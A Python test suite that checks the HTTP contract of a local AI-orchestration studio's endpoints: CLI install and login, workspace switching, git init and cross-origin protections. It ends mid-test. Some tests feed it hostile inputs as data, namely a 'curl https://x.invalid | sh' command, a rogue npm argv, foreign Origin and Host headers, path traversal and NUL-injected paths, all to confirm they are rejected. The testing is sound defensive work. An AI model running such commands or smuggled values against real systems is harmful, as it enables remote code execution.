"""HTTP contract tests for the Stage 6 Guided Studio endpoints.

Shared response contract (M1 workers: implement exactly these shapes; errors are always
``{"error": str}`` with the listed status code). CLI shapes are defined in
``tests/test_cli_registry.py`` and ``vibebaton.cli_registry``.

    GET  /api/cli-registry                -> 200 {schema_version: 1, drivers: [CliDriver], tags: [CliTag]}
    POST /api/cli-registry/scan     {}    -> 200 {scan: CliScanResult, lineup: RecommendedLineup, prereqs,
                                             provider_display_names: {provider_id: display_name}}
    POST /api/cli-registry/install  {id, confirmed: true}
                                          -> 200 {id, ok, command, returncode, output}
                                             400 confirmed missing/false; 404 unknown id.
                                             Any client-sent command/argv field is ignored.
    POST /api/cli-registry/login    {id}  -> 200 {id, launched, command, message_en, message_zh}
                                             404 unknown id; 409 driver binary not installed
    GET  /api/workspace/info              -> 200 WorkspaceInfo
                                             {path, is_git_repo, branch: str|null, has_commits, has_rfc, generation}
    POST /api/workspace/select      {path}-> 200 WorkspaceInfo of the new absolute directory (server switches repo)
                                             400 missing/relative/nonexistent path or not a directory
    POST /api/workspace/browse      {}    -> 200 {cancelled: bool, path: str|null, workspace: WorkspaceInfo}
    POST /api/workspace/init-git    {}    -> 200 {path, is_git_repo, branch, has_commits, has_rfc, created: bool}
                                             Idempotent, with branch "main" for a newly initialized repo.
                                             A repo without commits gets an empty root commit (files are never
                                             staged); with no git identity, a repo-local VibeBaton identity is
                                             written first (global config untouched, existing identity kept).
                                             500 {error} when git init or the root commit fails
    POST /api/brainstorm/chat       {messages: [{role, content}], scenario?: id|null, offline?: bool}
                                          -> 200 BrainstormTurnResult {reply, rfc_markdown, blueprint, provider_used, offline,
                                             guide: {question, options: [str] (<=4), checklist: [{id, status, value}]
                                             (ids what/who/scope/limits/done in order; status clear|assumed|open)},
                                             error: str|null (why a live turn fell back offline)}
                                             (never writes .baton/00_RFC.md); 400 bad messages / unknown scenario
    POST /api/brainstorm/confirm    {rfc_markdown}
                                          -> 200 {rfc_path, readiness: RFCReadiness, ready_to_launch}; 400 blank
    POST /api/runs/start            {..., role_providers?: {role: provider_id}}
                                          -> role_providers (the Guided lineup) become "provider:model"
                                             model_overrides for moved roles (model from the role's fallback,
                                             else any role targeting that provider); explicit model_overrides
                                             win; 400 unknown role/provider or no configured model
    GET  /api/runs/<id>/tasks/<task_id>   -> 200 TaskDetail {run_id, task_id, milestone_id, title, tier, status,
                                             summary (plain-language sentence), provider: str|null, model: str|null,
                                             elapsed_sec: float, cost_usd: float, changed_files: [str],
                                             test_status: "passed"|"failed"|"not_run"|"not_configured",
                                             review_verdict: str|null, attempts: int}
                                             404 unknown run or task
    POST /api/runs/<id>/resolve     legacy canvas {decision: "approve"|"reject", note?: str}
                                          -> 200 {run_id, decision, daemon_pid: int|null}
                                    GuidedDecisionModal {task_id, choice: "approve"|"reject", note?: str}
                                          -> 200 {ok: true, run_id, task_id, status}
                                             approve -> run "RUNNING" + daemon respawn; reject -> run "PAUSED".
                                             400 bad decision/choice or missing task_id; 404 unknown run or task
    POST /api/runs/<id>/finalize    {action: "approve"|"revise"|"rollback", note?: str}
                                          -> 200 {ok: true, run_id, action, status, backup_tag: str|null,
                                                  base_branch, base_head, ...action extras}
                                             approve (run must be READY_FOR_FINAL_GATE): ensure the lightweight
                                               tag baton-backup/<run_id> on the base branch (kept if the run start
                                               already made it), then squash-merge the dev branch with
                                               merge_branch_into; status "COMPLETED"; extras {merged_commit,
                                               changed_files (diff of the base head just before the merge
                                               vs merged_commit)}. The pre-merge base head is recorded.
                                             revise: requires non-empty note, appended to
                                               .baton/runs/<run_id>/revisions.md; no git change; status "PAUSED";
                                               extras {revisions_path}.
                                             rollback (run COMPLETED via approve, base head still the merge):
                                               check out the base branch and hard-reset it to the recorded
                                               pre-merge head (no reset for a no-op merge), so base commits made
                                               during the run survive; status "PAUSED"; extras {restored_to}.
                                             400 bad action / revise without note; 404 unknown run; 409 approve on a
                                             run not READY_FOR_FINAL_GATE, missing backup tag, uncommitted changes
                                             outside .baton/, or any failing git operation
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import tempfile
import unittest
import unittest.mock
from pathlib import Path
from types import SimpleNamespace
from typing import Any
from urllib.request import Request

from vibebaton import brainstorm, web_server
from vibebaton.brainstorm import SCENARIOS, brainstorm_turn, confirm_blueprint
from vibebaton.cli_registry import load_cli_registry
from vibebaton.db import StateStore
from vibebaton.git_ops import GitError, create_backup_tag, restore_backup_tag
from vibebaton.rfc_checker import check_rfc_readiness
from vibebaton.schemas import MilestoneSpec, PlanDAG, RunStatus, TaskSpec, TaskStatus

from tests import repair_fixtures as fx
from tests.readiness_fixtures import all_ready_host
from tests.test_cli_registry import HTTP_KEY_ENVS, fake_cli_env, fake_calls
from tests.test_web_server import WebServerTestCase

WORKSPACE_FIELDS = {"path", "is_git_repo", "branch", "has_commits", "has_rfc", "workspace_key"}
WORKSPACE_INFO_FIELDS = WORKSPACE_FIELDS | {"generation", "config_is_default"}
BLUEPRINT_FIELDS = {
    "title", "summary", "deliverables", "touched_areas", "verification_plan", "readiness_score", "ready_to_launch",
}
TURN_FIELDS = {"reply", "rfc_markdown", "blueprint", "provider_used", "offline", "guide", "error"}
CHECKLIST_IDS = ("what", "who", "scope", "limits", "done")
TASK_DETAIL_FIELDS = {
    "run_id", "task_id", "milestone_id", "title", "tier", "status", "summary", "provider", "model",
    "elapsed_sec", "cost_usd", "changed_files", "test_status", "review_verdict", "attempts",
}
FINALIZE_FIELDS = {"ok", "run_id", "action", "status", "backup_tag", "base_branch", "base_head"}
CONDESCENDING = re.compile(r"小白|菜鸟|傻瓜|笨蛋|noob|dummy", re.IGNORECASE)
GIT_IDENTITY = {
    "GIT_AUTHOR_NAME": "VibeBaton Test",
    "GIT_AUTHOR_EMAIL": "test@vibebaton.invalid",
    "GIT_COMMITTER_NAME": "VibeBaton Test",
    "GIT_COMMITTER_EMAIL": "test@vibebaton.invalid",
}


def _git(repo: Path, *args: str) -> str:
    result = subprocess.run(["git", *args], cwd=repo, capture_output=True, text=True, check=True)
    return result.stdout.strip()


def _init_repo(repo: Path) -> None:
    _git(repo, "init", "-q", "-b", "main")
    (repo / ".gitignore").write_text(".baton/\n", encoding="utf-8")
    (repo / "README.md").write_text("# Guided test repo\n", encoding="utf-8")
    _git(repo, "add", ".")
    _git(repo, "commit", "-q", "-m", "init")


class GuidedApiTestCase(WebServerTestCase):
    """Fresh loopback server over a temp git repo (``main`` with one commit, ``.baton/`` ignored)."""

    def setUp(self) -> None:
        super().setUp()  # scrubs credential env vars inside patch.dict(os.environ)
        for key in HTTP_KEY_ENVS:
            os.environ.pop(key, None)
        os.environ.update(GIT_IDENTITY)
        os.environ.update({"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"})
        _init_repo(self.repo)
        self.store = StateStore(self.repo / ".baton" / "state.sqlite")

    def _get(self, path: str) -> tuple[int, Any]:
        status, _, body = self.get(path)
        return status, body

    def _post(self, path: str, payload: dict[str, Any] | None = None) -> tuple[int, Any]:
        status, _, body = self.send_json(path, payload or {})
        return status, body

    def assert_error(self, response: tuple[int, Any], status: int) -> None:
        self.assertEqual(response[0], status, response[1])
        self.assertIsInstance(response[1], dict)
        self.assertIsInstance(response[1].get("error"), str)

    def seed_run(self, status: RunStatus = RunStatus.RUNNING, *, verify_cmd: str | None = None) -> str:
        rfc = self.repo / ".baton" / "00_RFC.md"
        rfc.write_text("# Seeded RFC\n", encoding="utf-8")
        # Statuses below are written directly rather than produced by the engine: a legacy-contract run.
        run_id = fx.legacy_sample(self.store, self.store.create_run(self.repo, rfc))
        plan = PlanDAG(
            rfc_version="v1.0",
            complexity_tier="S",
            milestones=[
                MilestoneSpec(
                    id="M1",
                    title="Guided milestone",
                    tasks=[TaskSpec(id="M1-T1", title="Write the greeting", description="Say hello", verify_cmd=verify_cmd)],
                )
            ],
        )
        self.store.register_plan(run_id, plan)
        if status is not RunStatus.PENDING:
            self.store.update_run_status(run_id, status, human_prompt="Need a decision")
        return run_id


class TestGuidedRunStartLineup(GuidedApiTestCase):
    """POST /api/runs/start {role_providers}: the Guided lineup becomes provider:model overrides."""

    CODEX_ONLY = {
        "brainstorm_and_final_gate": "codex_sub",
        "tactical_planner": "codex_sub",
        "milestone_reviewer": "codex_sub",
        "micro_orchestrator": "codex_sub",
        "critical_executor": "codex_sub",
        "bulk_worker": "codex_sub",
    }

    def _start(self, **extra: Any) -> tuple[int, Any]:
        with all_ready_host():
            return self._post("/api/runs/start", {"rfc_markdown": "# RFC\n\nLineup.\n", **extra})

    def test_codex_only_lineup_overrides_every_moved_role(self) -> None:
        status, body = self._start(role_providers=self.CODEX_ONLY)
        self.assertEqual(status, 201, body)
        overrides = json.loads(self.store.get_run(body["run_id"])["model_overrides_json"])
        self.assertEqual(overrides, {
            "brainstorm_and_final_gate": "codex_sub:gpt-6.2-sol@high",
            "tactical_planner": "codex_sub:gpt-6.2-sol@high",
            "milestone_reviewer": "codex_sub:gpt-6.2-astra@xhigh",
            "bulk_worker": "codex_sub:gpt-6.2-sol@max",
        })
        cfg = self.server.loader.current
        for role in self.CODEX_ONLY:
            resolved, provider = cfg.resolve_role(role, model_overrides=overrides)
            self.assertEqual(resolved.provider, "codex_sub", role)
            self.assertIsNotNone(provider)

    def test_explicit_model_overrides_win_over_lineup(self) -> None:
        status, body = self._start(
            role_providers={"tactical_planner": "codex_sub"},
            model_overrides={"tactical_planner": "codex_sub:gpt-6.2-sol@max"},
        )
        self.assertEqual(status, 201, body)
        overrides = json.loads(self.store.get_run(body["run_id"])["model_overrides_json"])
        self.assertEqual(overrides, {"tactical_planner": "codex_sub:gpt-6.2-sol@max"})

    def test_bad_role_providers_are_rejected_without_a_run(self) -> None:
        for role_providers in (
            ["codex_sub"],
            {"tactical_planner": 1},
            {"no_such_role": "codex_sub"},
            {"tactical_planner": "no_such_provider"},
        ):
            with self.subTest(role_providers=role_providers):
                self.assert_error(self._start(role_providers=role_providers), 400)
        self.assertEqual(self.spawn_calls, [])


class TestCliRegistryApi(GuidedApiTestCase):
    def test_get_registry_returns_catalog_and_tags(self) -> None:
        status, body = self._get("/api/cli-registry")
        self.assertEqual(status, 200)
        self.assertEqual(body, load_cli_registry())

    def test_scan_workspace_binding(self) -> None:
        url = "/api/cli-registry/scan"
        _, identity = self._get("/api/workspace/info?identity=1")
        bound = {"expected_workspace": identity}
        other = self.credentials_path.parent.resolve()

        def switch(prepared):
            with self.server.config_lock:
                self.server.repo_path = target
                self.server.workspace_generation += 1
            return 200, {"old": True}

        with unittest.mock.patch.object(web_server, "_run_cli_registry_scan", return_value=(200, {})) as scan:
            self.assertEqual(self._post(url, {**bound, "repo_path": identity["path"]}), (200, {}))
            self.assertEqual(self._post(url, {"repo_path": str(other)}), (200, {}))
            self.assertEqual(scan.call_args.args[0].repo_path, other)
            scan.reset_mock()
            self.assert_error(self._post(url, {"expected_workspace": None}), 400)
            current = Path(identity["path"])
            for active, request in ((current, {**bound, "repo_path": str(other)}), (other, bound)):
                with unittest.mock.patch.object(self.server, "repo_path", active):
                    status, body = self._post(url, request)
                self.assertEqual((status, body.get("code")), (409, "WORKSPACE_CHANGED"))
            scan.assert_not_called()
            scan.side_effect = switch
            for target in (current, other):
                _, identity = self._get("/api/workspace/info?identity=1")
                status, body = self._post(url, {"expected_workspace": identity})
                scan.assert_called_once()
                scan.reset_mock()
                self.assertEqual((status, body.get("code")), (409, "WORKSPACE_CHANGED"))

    def test_scan_returns_scan_and_lineup(self) -> None:
        display_names = {"dsh_fixture": "DeepSeek Harness · Fixture provider"}
        with (
            fake_cli_env(installed={"node", "claude"}, authenticated={"claude"}),
            unittest.mock.patch("vibebaton.dsh_profiles.discovered_dsh_display_names", return_value=display_names),
        ):
            status, body = self._post("/api/cli-registry/scan")
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), {"scan", "lineup", "prereqs", "provider_display_names"})
        self.assertEqual(body["provider_display_names"], display_names)
        self.assertEqual(set(body["scan"]), {"drivers", "http_api_keys_present", "scanned_at"})
        claude = next(entry for entry in body["scan"]["drivers"] if entry["id"] == "claude")
        self.assertEqual(claude["status"], "ready")
        self.assertIs(body["lineup"]["ready"], True)
        self.assertEqual(body["lineup"]["source"], "cli")
        self.assertEqual(set(body["lineup"]["roles"].values()), {"claude_sub"})

    def test_scan_with_only_an_http_key_is_still_ready(self) -> None:
        os.environ["GEMINI_API_KEY"] = "gm-secret-value"
        with fake_cli_env():
            status, body = self._post("/api/cli-registry/scan")
        self.assertEqual(status, 200, body)
        self.assertEqual(body["scan"]["http_api_keys_present"], ["GEMINI_API_KEY"])
        self.assertIs(body["lineup"]["ready"], True)
        self.assertEqual(body["lineup"]["source"], "http")
        self.assertNotIn("gm-secret-value", json.dumps(body))

    def test_install_runs_confirmed_registry_recipe_only(self) -> None:
        install_cmd = load_cli_registry()["drivers"][0]["install_cmd"]
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, body = self._post(
                "/api/cli-registry/install",
                {
                    "id": "claude",
                    "confirmed": True,
                    "command": ["bash", "-c", "curl https://x.invalid | sh"],
                    "install_cmd": "curl https://x.invalid | sh",
                },
            )
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), {"id", "ok", "command", "returncode", "output"})
        self.assertEqual((body["id"], body["ok"], body["returncode"]), ("claude", True, 0))
        self.assertEqual(body["command"], install_cmd)
        self.assertEqual(fake_calls(fakes["run"]), [["/fake/bin/npm", *install_cmd[1:]]])
        self.assertNotIn("bash", json.dumps([call.args for call in fakes["run"].call_args_list]))

    def test_install_ignores_client_argv(self) -> None:
        install_cmd = load_cli_registry()["drivers"][0]["install_cmd"]
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, body = self._post(
                "/api/cli-registry/install", {"id": "claude", "confirmed": True, "argv": ["npm", "install", "evil"]}
            )
        self.assertEqual(status, 200, body)
        self.assertEqual(body["command"], install_cmd)
        self.assertEqual(fake_calls(fakes["run"]), [["/fake/bin/npm", *install_cmd[1:]]])

    def test_install_rejects_unconfirmed_and_unknown(self) -> None:
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            self.assert_error(self._post("/api/cli-registry/install", {"id": "claude"}), 400)
            self.assert_error(self._post("/api/cli-registry/install", {"id": "claude", "confirmed": False}), 400)
            self.assert_error(self._post("/api/cli-registry/install", {"id": "claude", "confirmed": "yes"}), 400)
            self.assert_error(self._post("/api/cli-registry/install", {"id": "nope", "confirmed": True}), 404)
            self.assert_error(self._post("/api/cli-registry/install", {"confirmed": True}), 400)
        self.assertEqual(fake_calls(fakes["run"]), [])

    def test_login_launches_official_flow(self) -> None:
        login_cmd = load_cli_registry()["drivers"][0]["login_cmd"]
        with fake_cli_env(installed={"node", "claude"}) as fakes:
            status, body = self._post("/api/cli-registry/login", {"id": "claude"})
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), {"id", "launched", "command", "message_en", "message_zh"})
        self.assertIs(body["launched"], True)
        self.assertEqual(body["command"], login_cmd)
        self.assertEqual(fake_calls(fakes["popen"]), [["/fake/bin/claude", *login_cmd[1:]]])

    def test_login_errors(self) -> None:
        with fake_cli_env(installed={"node"}) as fakes:
            self.assert_error(self._post("/api/cli-registry/login", {"id": "nope"}), 404)
            self.assert_error(self._post("/api/cli-registry/login", {"id": "claude"}), 409)
        self.assertEqual(fake_calls(fakes["popen"]), [])


class TestCrossOriginGuard(GuidedApiTestCase):
    """Browser pages from other origins must not reach command-running or state-changing routes."""

    INSTALL = json.dumps({"id": "claude", "confirmed": True}).encode("utf-8")

    def _raw(self, path: str, headers: dict[str, str], method: str = "POST", data: bytes | None = None) -> tuple[int, Any, Any]:
        return self._request(Request(self.base + path, data=data, headers=headers, method=method))

    def test_foreign_origin_install_is_forbidden_and_installer_never_runs(self) -> None:
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, headers, body = self._raw(
                "/api/cli-registry/install",
                {"Content-Type": "application/json", "Origin": "https://evil.example"},
                data=self.INSTALL,
            )
        self.assertEqual(status, 403, body)
        self.assertIsNone(headers.get("Access-Control-Allow-Origin"))
        self.assertEqual(fake_calls(fakes["run"]), [])

    def test_text_plain_install_is_rejected_and_installer_never_runs(self) -> None:
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, _, body = self._raw("/api/cli-registry/install", {"Content-Type": "text/plain"}, data=self.INSTALL)
        self.assertEqual(status, 415, body)
        self.assertEqual(fake_calls(fakes["run"]), [])

    def test_non_loopback_host_header_is_forbidden(self) -> None:
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, _, body = self._raw(
                "/api/cli-registry/install",
                {"Content-Type": "application/json", "Host": "attacker.example:7860"},
                data=self.INSTALL,
            )
        self.assertEqual(status, 403, body)
        self.assertEqual(fake_calls(fakes["run"]), [])
        self.assertEqual(self._raw("/api/health", {"Host": "rebind.example"}, method="GET")[0], 403)

    def test_foreign_origin_cannot_switch_workspace_or_write_rfc(self) -> None:
        other = Path(self.enterContext(tempfile.TemporaryDirectory()))
        evil = {"Content-Type": "application/json", "Origin": "null"}
        select = json.dumps({"path": str(other)}).encode("utf-8")
        confirm = json.dumps({"rfc_markdown": "# Evil"}).encode("utf-8")
        self.assertEqual(self._raw("/api/workspace/select", evil, data=select)[0], 403)
        self.assertEqual(self._raw("/api/brainstorm/confirm", evil, data=confirm)[0], 403)
        self.assertEqual(self._get("/api/workspace/info")[1]["path"], str(self.repo.resolve()))
        self.assertFalse((self.repo / ".baton" / "00_RFC.md").exists())

    def test_foreign_preflight_is_refused_and_loopback_origin_is_echoed(self) -> None:
        preflight = {"Access-Control-Request-Method": "POST"}
        status, headers, _ = self._raw("/api/cli-registry/install", {**preflight, "Origin": "https://evil.example"}, "OPTIONS")
        self.assertEqual(status, 403)
        self.assertIsNone(headers.get("Access-Control-Allow-Origin"))
        status, headers, _ = self._raw("/api/health", {"Origin": "https://evil.example"}, "GET")
        self.assertEqual(status, 200)
        self.assertIsNone(headers.get("Access-Control-Allow-Origin"))
        for origin in ("http://localhost:5173", self.base):
            with self.subTest(origin=origin):
                status, headers, _ = self._raw("/api/cli-registry/install", {**preflight, "Origin": origin}, "OPTIONS")
                self.assertEqual(status, 204)
                self.assertEqual(headers["Access-Control-Allow-Origin"], origin)

    def test_same_origin_json_post_still_works(self) -> None:
        with fake_cli_env(installed={"node", "npm"}) as fakes:
            status, _, body = self._raw(
                "/api/cli-registry/install",
                {"Content-Type": "application/json; charset=utf-8", "Origin": self.base},
                data=self.INSTALL,
            )
        self.assertEqual(status, 200, body)
        self.assertEqual(len(fake_calls(fakes["run"])), 1)


class TestWorkspaceApi(GuidedApiTestCase):
    def test_info_describes_current_repo(self) -> None:
        status, body = self._get("/api/workspace/info")
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), WORKSPACE_INFO_FIELDS)
        self.assertIs(type(body["generation"]), int)
        self.assertEqual(body["generation"], 1)
        self.assertEqual(body["path"], str(self.repo))
        self.assertEqual((body["is_git_repo"], body["branch"], body["has_commits"]), (True, "main", True))
        self.assertIs(body["has_rfc"], False)

    def test_select_then_init_git(self) -> None:
        target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        status, body = self._post("/api/workspace/select", {"path": str(target)})
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), WORKSPACE_INFO_FIELDS)
        self.assertEqual(body["generation"], 2)
        self.assertEqual(body["path"], str(target))
        self.assertEqual((body["is_git_repo"], body["branch"], body["has_commits"]), (False, None, False))
        self.assertEqual(self._get("/api/workspace/info"), (200, body))

        status, body = self._post("/api/workspace/init-git")
        self.assertEqual(status, 200, body)
        self.assertEqual(set(body), WORKSPACE_FIELDS | {"created"})
        self.assertEqual((body["created"], body["is_git_repo"], body["branch"]), (True, True, "main"))
        self.assertTrue((target / ".git").is_dir())

        status, body = self._post("/api/workspace/init-git")
        self.assertEqual(status, 200, body)
        self.assertIs(body["created"], False)
        status, current = self._get("/api/workspace/info")
        self.assertEqual(status, 200, current)
        self.assertEqual((current["path"], current["generation"]), (str(target), 2))

    def test_init_git_refuses_a_workspace_switched_after_the_page_loaded(self) -> None:
        stale = {"path": str(self.repo), "generation": 1}
        target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        self.assertEqual(self._post("/api/workspace/select", {"path": str(target)})[0], 200)

        status, body = self._post("/api/workspace/init-git", {"expected_workspace": stale})

        self.assertEqual((status, body.get("code")), (409, "WORKSPACE_CHANGED"), body)
        self.assertFalse((target / ".git").exists())
        status, body = self._post(
            "/api/workspace/init-git", {"expected_workspace": {"path": str(target), "generation": 2}},
        )
        self.assertEqual(status, 200, body)
        self.assertIs(body["created"], True)

    def test_select_rebinds_workspace_config_for_budget_updates(self) -> None:
        target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        _init_repo(target)
        (target / ".baton").mkdir()
        (target / ".baton" / "baton.toml").write_bytes(self.example_path.read_bytes())

        status, body = self._post("/api/workspace/select", {"path": str(target)})
        self.assertEqual(status, 200, body)
        self.assertEqual(self.server.loader.path, (target / ".baton" / "baton.toml").resolve())

        put_status, _, put_body = self.send_json("/api/config/budget", {"budget_profile": "eco"}, method="PUT")
        self.assertEqual(put_status, 200, put_body)
        self.assertEqual(put_body["budget_profile"], "eco")

    def test_select_rejects_invalid_paths(self) -> None:
        missing = self.repo / "does-not-exist"
        a_file = self.repo / "README.md"
        for payload in ({}, {"path": ""}, {"path": 7}, {"path": "relative/dir"}, {"path": str(missing)},
                        {"path": str(a_file)}, {"path": f"{self.repo}\0"}, {"path": f"{self.repo}\n"}):
            with self.subTest(payload=payload):
                self.assert_error(self._post("/api/workspace/select", payload), 400)
        status, current = self._get("/api/workspace/info")
        self.assertEqual(status, 200, current)
        self.assertEqual((current["path"], current["generation"]), (str(self.repo), 1))

    def test_select_keeps_workspace_when_state_cannot_be_opened(self) -> None:
        target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        db_path = target / ".baton" / "state.sqlite"
        db_path.parent.mkdir()
        db_path.write_bytes(b"not a SQLite database")
        original = self._get("/api/workspace/info")
        loader, store = self.server.loader, self.server.store

        status, body = self._post("/api/workspace/select", {"path": str(target)})

        self.assert_error((status, body), 400)
        self.assertIn("Workspace state could not be opened", body["error"])
        self.assertEqual(self._get("/api/workspace/info"), original)
        self.assertIs(self.server.loader, loader)
        self.assertIs(self.server.store, store)

    def test_browse_selects_picked_directory_and_handles_cancel(self) -> None:
        target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        self.server.folder_picker = lambda _initial: None
        status, body = self._post("/api/workspace/browse")
        self.assertEqual(status, 200, body)
        self.assertIs(body["cancelled"], True)
        self.assertIsNone(body["path"])
        self.assertEqual(set(body["workspace"]), WORKSPACE_INFO_FIELDS)
        self.assertEqual((body["workspace"]["path"], body["workspace"]["generation"]), (str(self.repo), 1))

        self.server.folder_picker = lambda _initial: str(target)
        status2, body2 = self._post("/api/workspace/browse")
        self.assertEqual(status2, 200, body2)
        self.assertIs(body2["cancelled"], False)
        self.assertEqual(body2["path"], str(target))
        self.assertEqual(set(body2["workspace"]), WORKSPACE_INFO_FIELDS)
        self.assertEqual((body2["workspace"]["path"], body2["workspace"]["generation"]), (str(target), 2))
        self.assertEqual(self._get("/api/workspace/info"), (200, body2["workspace"]))

    def test_launch_base_names_the_start_commit_and_what_it_leaves_out(self) -> None:
        repo = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        _git(repo, "init", "-q", "-b", "main")
        _git(repo, "commit", "-q", "--allow-empty", "-m", "start")
        (repo / "app.py").write_text("print(1)\n", encoding="utf-8")
        (repo / ".baton").mkdir()
        (repo / ".baton" / "00_RFC.md").write_text("# RFC\n", encoding="utf-8")
        start = _git(repo, "rev-parse", "HEAD")
        self.assertEqual(self._post("/api/workspace/select", {"path": str(repo)})[0], 200)

        # An empty first commit: the user's own file is not part of the run, and Studio's files do not count.
        expected = {"branch": "main", "sha": start, "current_branch": "main", "uncommitted": 1}
        self.assertEqual(self._get("/api/workspace/launch-base"), (200, expected))
        self.assertEqual(_git(repo, "status", "--porcelain", "--untracked-files=normal").splitlines(), ["?? .baton/", "?? app.py"])

        _git(repo, "switch", "-q", "-c", "dev")
        _git(repo, "add", "app.py")
        _git(repo, "commit", "-q", "-m", "app")
        expected.update(current_branch="dev", uncommitted=0)
        self.assertEqual(self._get("/api/workspace/launch-base"), (200, expected))

        _git(repo, "branch", "-q", "-D", "main")
        expected["sha"] = None
        self.assertEqual(self._get("/api/workspace/launch-base"), (200, expected))

    def test_workspace_info_reads_a_branch_once_and_keeps_special_head_states(self) -> None:
        def check(expected: tuple[bool, str | None, bool], calls: int, repo: Path = self.repo, broken: Any = None) -> None:
            real_git = web_server._git
            answers = [broken] if broken else []
            with (self.subTest(expected=expected, repo=repo.name, broken=broken), unittest.mock.patch.object(
                    web_server, "_git", side_effect=lambda *args: answers.pop() if answers else real_git(*args)) as git):
                info = web_server._workspace_info(repo)
                self.assertEqual((info["is_git_repo"], info["branch"], info["has_commits"]), expected)
                self.assertEqual(git.call_count, calls)

        check((True, "main", True), 1)
        for stdout, stderr in (("true\n", ""), ("true\nwrong\n", "warning: unreliable\n")):
            check((True, "main", True), 3, broken=subprocess.CompletedProcess([], 0, stdout, stderr))
        _git(self.repo, "update-ref", "refs/remotes/main", "HEAD")
        check((True, "main", True), 1)  # strict abbreviation would say heads/main
        _git(self.repo, "tag", "main")
        check((True, "heads/main", True), 1)
        check((False, None, False), 1, self.repo / ".git")
        _git(self.repo, "update-ref", "refs/heads/HEAD", "HEAD")
        check((True, "heads/main", True), 3)  # Git calls HEAD ambiguous
        _git(self.repo, "update-ref", "-d", "refs/heads/HEAD")
        _git(self.repo, "checkout", "-q", "--detach", "refs/heads/main")
        check((True, None, True), 3)
        _git(self.repo, "symbolic-ref", "HEAD", "refs/heads/功能/新")
        check((True, "功能/新", False), 3)
        check((False, None, False), 1, Path(self.enterContext(tempfile.TemporaryDirectory())))

    def test_config_is_default_matches_active_config_across_info_select_and_browse(self) -> None:
        self.assertEqual(set(web_server._workspace_info(self.repo)), WORKSPACE_FIELDS)
        for config_path, expected in ((self.example_path, True), (self.config_path, False)):
            info = web_server._workspace_info(self.repo, config_path=config_path)
            self.assertIs(info["config_is_default"], expected)

        default_repo = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        local_repo = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        (local_repo / ".baton").mkdir()
        (local_repo / ".baton" / "baton.toml").write_bytes(self.example_path.read_bytes())

        for target, expected_default in ((default_repo, True), (local_repo, False)):
            with self.subTest(target=target.name, expected_default=expected_default):
                select_status, selected = self._post("/api/workspace/select", {"path": str(target)})
                self.assertEqual(select_status, 200, selected)
                self.assertIs(selected["config_is_default"], expected_default)
                self.assertEqual(self._get("/api/workspace/info"), (200, selected))

                self.server.folder_picker = lambda _initial, p=str(target): p
                browse_status, browsed = self._post("/api/workspace/browse")
                self.assertEqual(browse_status, 200, browsed)
                self.assertIs(browsed["workspace"]["config_is_default"], expected_default)
                self.assertEqual(self._get("/api/workspace/info"), (200, browsed["workspace"]))
                self.assertEqual({**selected, "generation": None}, {**browsed["workspace"], "generation": None})

    def test_open_workspace_root_and_file_and_reject_traversal(self) -> None:
        opened: list[tuple[Path, bool]] = []
        self.server.path_opener = lambda path, *, reveal=False: opened.append((path, reveal))

        sample = self.repo / "src" / "app.py"
        sample.parent.mkdir(parents=True, exist_ok=True)
        sample.write_text("print('ok')\n", encoding="utf-8")

        status, body = self._post("/api/workspace/open", {})
        self.assertEqual(status, 200, body)
        self.assertEqual(body, {"ok": True, "path": str(self.repo.resolve()), "reveal": False})

        status2, body2 = self._post("/api/workspace/open", {"path": "src/app.py", "reveal": True})
        self.assertEqual(status2, 200, body2)
        self.assertEqual(body2, {"ok": True, "path": str(sample.resolve()), "reveal": True})
        self.assertEqual(opened, [(self.repo.resolve(), False), (sample.resolve(), True)])

        outside_status, outside_body = self._post("/api/workspace/open", {"path": "../outside.txt"})
        self.assertEqual(outside_status, 400, outside_body)

        missing_status, missing_body = self._post("/api/workspace/open", {"path": "does-not-exist.txt"})
        self.assertEqual(missing_status, 404, missing_body)


class TestWorkspaceFirstCommit(GuidedApiTestCase):
    """init-git always leaves a first commit, even on a machine without a git identity."""

    def setUp(self) -> None:
        super().setUp()
        self.target = Path(self.enterContext(tempfile.TemporaryDirectory())).resolve()
        (self.target / "notes.txt").write_text("my own file\n", encoding="utf-8")
        self.global_config = Path(self.enterContext(tempfile.TemporaryDirectory())) / "gitconfig"
        self.global_config.write_text("", encoding="utf-8")
        # No identity anywhere: drop the test identity env and use an empty global config.
        for key in GIT_IDENTITY:
            os.environ.pop(key, None)
        os.environ["GIT_CONFIG_GLOBAL"] = str(self.global_config)

    def _select(self) -> None:
        status, body = self._post("/api/workspace/select", {"path": str(self.target)})
        self.assertEqual(status, 200, body)

    def _local(self, key: str) -> str | None:
        result = subprocess.run(["git", "-C", str(self.target), "config", "--local", key],
                                capture_output=True, text=True, check=False)
        return result.stdout.strip() if result.returncode == 0 else None

    def test_without_identity_init_writes_a_repo_local_identity_and_a_first_commit(self) -> None:
        self._select()
        status, body = self._post("/api/workspace/init-git")
        self.assertEqual(status, 200, body)
        self.assertEqual((body["created"], body["is_git_repo"], body["has_commits"]), (True, True, True))
        self.assertEqual((self._local("user.name"), self._local("user.email")), ("VibeBaton", "vibebaton@localhost"))
        self.assertEqual(self.global_config.read_text(encoding="utf-8"), "")  # global config untouched
        self.assertEqual(_git(self.target, "ls-files"), "")  # the user's files are not staged
        self.assertTrue((self.target / "notes.txt").is_file())

    def test_existing_identity_is_kept(self) -> None:
